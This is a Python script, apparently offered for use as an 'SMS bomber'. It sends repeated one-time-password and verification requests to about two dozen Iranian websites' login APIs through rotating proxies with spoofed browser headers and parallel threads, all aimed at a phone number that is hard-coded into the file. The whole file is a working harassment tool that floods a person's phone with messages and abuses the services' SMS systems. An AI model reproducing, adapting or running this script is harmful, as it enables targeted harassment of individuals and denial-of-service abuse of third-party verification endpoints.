from random import choice
import requests
import threading


def sms_bomber(urls):
    heads = [
    {'User-Agent': 'Mozilla/5.0 (Windows NT 11.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.129 Safari/537.36','Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8','Accept-Language': 'en-US,en;q=0.9','Accept-Encoding': 'gzip, deflate, br','Connection': 'keep-alive','Upgrade-Insecure-Requests': '1','Cache-Control': 'max-age=0','DNT': '1',},
    {'User-Agent': 'Mozilla/5.0 (Windows NT 11.0; Win64; x64; rv:115.0) Gecko/20100101 Firefox/115.0','Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8','Accept-Language': 'en-US,en;q=0.7','Accept-Encoding': 'gzip, deflate, br','Connection': 'keep-alive','Upgrade-Insecure-Requests': '1','Cache-Control': 'max-age=0','DNT': '1',},
    {'User-Agent': 'Mozilla/5.0 (Macintosh; Intel Mac OS X 13_4_1) AppleWebKit/537.36 (KHTML, like Gecko) Version/17.0 Safari/537.36','Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8','Accept-Language': 'en-US,en;q=0.9','Accept-Encoding': 'gzip, deflate, br','Connection': 'keep-alive','Upgrade-Insecure-Requests': '1','Cache-Control': 'max-age=0','DNT': '1',},
    {'User-Agent': 'Mozilla/5.0 (Windows NT 11.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.129 Safari/537.36 Edg/120.0.2210.61','Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8','Accept-Language': 'en-US,en;q=0.9','Accept-Encoding': 'gzip, deflate, br','Connection': 'keep-alive','Upgrade-Insecure-Requests': '1','Cache-Control': 'max-age=0','DNT': '1',},
    {'User-Agent': 'Mozilla/5.0 (Linux; Android 13; Pixel 7 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.129 Mobile Safari/537.36','Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8','Accept-Language': 'en-US,en;q=0.9','Accept-Encoding': 'gzip, deflate, br','Connection': 'keep-alive','Upgrade-Insecure-Requests': '1','Cache-Control': 'max-age=0','DNT': '1',}
]
    list_proxy = ["http://31.47.58.37:80", "http://185.105.102.189:80", "http://80.249.112.162:80"]
    proxy = choice(list_proxy)
    proxies = {
        'http': proxy,
        }
    
    for i in range(1):
        random_head = choice(heads)
        requ = None
        for url in urls:
            #print(f"{url[0]}: ")
            if len(url) == 3:
                try:
                    requ = requests.post(url=url[1], json=url[2], headers=random_head, proxies=proxies)
                except:
                    pass
            elif url[0] in "trob" or url[0] in "snova" or url[0] in "harajify":
                try:
                    requ = requests.get(url=url[1],  headers=random_head, proxies=proxies)
                except:
                    pass
            else:
                try:
                    requ = requests.post(url=url[1],  headers=random_head, proxies=proxies)
                except:
                    pass
            print(requ)
            print(url[0])



def sms_thread(number, count):
    for _ in range(count):
        list1 = [["shab","https://api.shab.ir/api/fa/sandbox/v_1_4/auth/login-otp", {"country_code"	: "+98", "mobile" :f"{number}"}],
            ["divar","https://api.divar.ir/v5/auth/authenticate", {"phone":f"{number}"}],
            ["technopay", "https://api.technopay.ir/api/customer/auth/send-otp", {"mobile":number}],
            ["sheypoor","https://www.sheypoor.com/api/v10.0.0/auth/send", {"username":f"{number}"}]]

        list2 = [["harajify",f"https://harajify.com/api/account/CheckUserName/{number}"],
            ["pindo","https://api.pindo.ir/v1/user/login-register/", {"phone":f"{number}"}],
            ["ba salam", "https://auth.basalam.com/captcha/otp-request", {"client_id": 11,"mobile":f"{number}"}],
            ["mobit", "https://api.mobit.ir/api/web/v8/register/register", {"hash_1":"1738866690","hash_2":"667eccff8e5fdbf60da424e18d3ff2bdeab443f2081dede62b8851b2813df4a3","number":number}]]

        list3 = [["zoodex", "https://admin.zoodex.ir/api/v1/login/checking", {"mobile":number,"referrer":"zoodex.ir"}],
            ["snapmarket", f"https://api.snapp.market/mart/v1/user/loginMobileWithNoPass?cellphone={number}"],
            ["bit24","https://bit24.cash/auth/api/sso/v2/users/auth/register/send-code", {"mobile":f"{number}", "country_code":"98"}],
            ["digicall", "https://api.digikala.com/v1/user/authenticate/", {"backUrl":"/", "otp_call":"false", "username":f"{number}"}]]

        list4 = [["sanjagh", "https://sanjagh.pro/reborn-api/exp/api/session/v2/registerCell", {"cell":number}],
            ["carname", "https://provider.kaas.karnameh.com/api/auth/otp/send/", {"phone_number":f"{number}"}],
            ["gharar", "https://gharar.ir/users/phone_number/", {"phone":number}],
            ["pinket", "https://pinket.com/api/cu/v2/phone-verification", {"phoneNumber":number}]]

        list5 = [["dap", "https://api.daapapp.com/api/v1/client/otp/sms/send", {"mobile":f"{number}"}],
            ["nikaro", "https://panel.nikaro.ir/api/v3/login", {"select_role":2, "username":"09904490922" }],
            ["vitrin", "https://www.vitrin.shop/api/v1/user/request_code", {"phone_number":number, "forgot_password":False}]]

        list6  = [["trob",f"https://api.torob.com/v4/user/phone/send-pin/?phone_number={number}"],
            ["sms.ir","https://appapi.sms.ir/api/app/auth/sign-up/verification-code", f"{number}"],
            ["technogold","	https://api.technogold.gold/auth/register", {"mobileNumber" : f"{number}"}],
            ["harfeakhar","https://api.harfeakhar.tv/api/v1/vod/auth", {"mobile" : f"{number}"}]]

        thread1 = threading.Thread(target=sms_bomber, args=(list1,))
        #print("thread1")
        thread2 = threading.Thread(target=sms_bomber, args=(list2,))
        #print("thread2")
        thread3 = threading.Thread(target=sms_bomber, args=(list3,))
        #print("thread3")
        thread4 = threading.Thread(target=sms_bomber, args=(list4,))
        #print("thread4")
        thread5 = threading.Thread(target=sms_bomber, args=(list5,))
        #print("thread5")
        thread6 = threading.Thread(target=sms_bomber, args=(list6,))
        #print("thread6")

        thread1.start()
        thread2.start()
        thread3.start()
        thread4.start()
        thread5.start()
        thread6.start()

        thread1.join()
        thread2.join()
        thread3.join()
        thread4.join()
        thread5.join()
        thread6.join()

number = "09904490922"
number2 = "09942003665"
sms_thread("09942003665", 1)
#sms_bomber([["technopay", "https://admin.zoodex.ir/api/v1/login/checking", {"mobile":"09904490922","referrer":"zoodex.ir"}]])
#sms_bomber([["harajify",f"https://apigateway.okala.com/api/voyager/C/CustomerAccount/CheckHasPassword?mobile=09904490922"]])